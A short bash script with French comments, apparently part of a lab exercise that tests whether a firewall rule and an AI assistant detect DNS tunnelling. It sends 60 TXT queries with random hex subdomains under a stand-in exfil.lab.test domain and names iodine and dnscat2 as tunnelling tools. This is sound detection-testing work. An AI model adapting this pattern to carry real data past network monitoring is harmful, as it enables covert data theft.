#!/usr/bin/env bash
# A3 – Tunnel DNS simulé : requêtes TXT avec de longs sous-domaines aléatoires.
# Lancer depuis : PC employé 2.  Outil : dig (dnsutils).
# (Pour un test plus réaliste, iodine ou dnscat2 sont possibles.)
# Attendu A : non détecté.  Attendu B : alerte (règle DNS + assistant IA). SID : à compléter avec P5.
source "$(dirname "$0")/../config.sh"
avertissement
N="${N:-60}"
for i in $(seq 1 "$N"); do
  label=$(head -c 24 /dev/urandom | od -An -tx1 | tr -d ' \n')   # 48 caractères
  dig @"$FW_EMP" "${label}.exfil.lab.test" TXT +short +time=1 +tries=1 > /dev/null
done
echo "$N requêtes DNS envoyées vers $FW_EMP"
